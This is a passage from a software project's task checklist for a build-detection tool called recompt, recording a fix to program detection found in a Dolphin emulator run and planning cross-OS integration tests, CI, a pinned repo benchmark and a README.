    - Found by the 11.15 Dolphin run (2026-12-19, after 11.23):
      `Source/Core/DolphinQt/MainWindow.cpp:35` includes
      `qpa/qplatformnativeinterface.h`; the plan listed
      `cmake-config Qt6GuiPrivate: no package found`
  - [X] 11.22 Write tests, then make program detection skip every folder
    whose name starts with `.` (`.FetchContent` and others) and `_deps`.
    Files without the execute bit and an empty result (exit 4) are
    already handled (`collect.py`) [verify: auto-test]
    - Found by the 11.15 Dolphin run: `.FetchContent/mgba/cinema/gb/
      blargg/cpu_instrs/01-special/test.gb` was reported as the built
      program
    → 646 passed, 0 failed (2026-12-19)
    → live: the program scan of the cached Dolphin clone, from just
      before the ROM's modification time, finds no candidate (the old
      rules returned the ROM) [live] (2026-12-19)

- [ ] 10.0 **User Story:** As a maintainer, I want end-to-end tests on
  all three OSes, a pinned benchmark set and a README so that success
  targets are measurable and users can install and run recompt [9/0]
  - [ ] 10.1 Add small fixture projects for the compiled ecosystems
    (Rust, Go, C/C++) under `tests/integration/projects/` and an
    integration test building each through the pipeline with the runner
    for the current OS; the test uses a fake UI whose `review()` returns
    True (runs without a terminal otherwise exit 5) and no LLM backend
    [verify: docker]
  - [ ] 10.2 Add small fixture projects for the interpreted ecosystems
    (Node, Python) and an integration test that checks each returned
    launch command starts the app; same fake UI as 10.1
    [verify: docker]
  - [ ] 10.3 Create `.github/workflows/ci.yml`: matrix `ubuntu-latest`,
    `macos-latest`, `windows-latest`; Python 3.11; unit and
    `integration` tests on all three, `container` tests on Ubuntu only
    [verify: code-only]
  - [ ] 10.4 Push and confirm all three CI jobs pass; on macOS and
    Windows, a Rust fixture whose `cargo` is installed in the same run
    covers the PATH refresh (11.17) [verify: observation]
  - [ ] 10.5 Create `tests/benchmark/repos.yaml`: a separate list of 15
    public repos for each OS, 3 per ecosystem, each a command-line or
    desktop app with a documented build, pinned to a commit
    [verify: code-only]
  - [ ] 10.6 Write and pass a test that every pinned commit in
    `repos.yaml` exists on its remote (marker `integration`)
    [verify: auto-test]
  - [ ] 10.7 Implement the benchmark runner (marker `benchmark`): runs
    each repo for the current OS with `--yes` and a named LLM backend
    (`--llm claude`, `ollama` or `none`), and writes a report with the
    backend used, the success rate against the targets (Linux >= 14/15,
    macOS and Windows >= 11/15) and average `prompts_asked`; with
    `--llm none` the report says packages listed only in documents were
    not read; unit-test the report math with faked results
    [verify: auto-test]
  - [ ] 10.8 User runs the benchmark on each OS and the results are
    recorded in the task folder, with the LLM backend of each run; the
    macOS and Windows runs include at least one repo whose toolchain is
    installed during the run (PATH refresh, 11.17)
    [verify: manual-run-user]
  - [ ] 10.9 Write `README.md`: what recompt does, install with `pipx`
    and the `claude` / `ollama` extras, usage, exit codes, the Linux
    container requirement, what recompt leaves behind and how to remove
    it [verify: code-only]
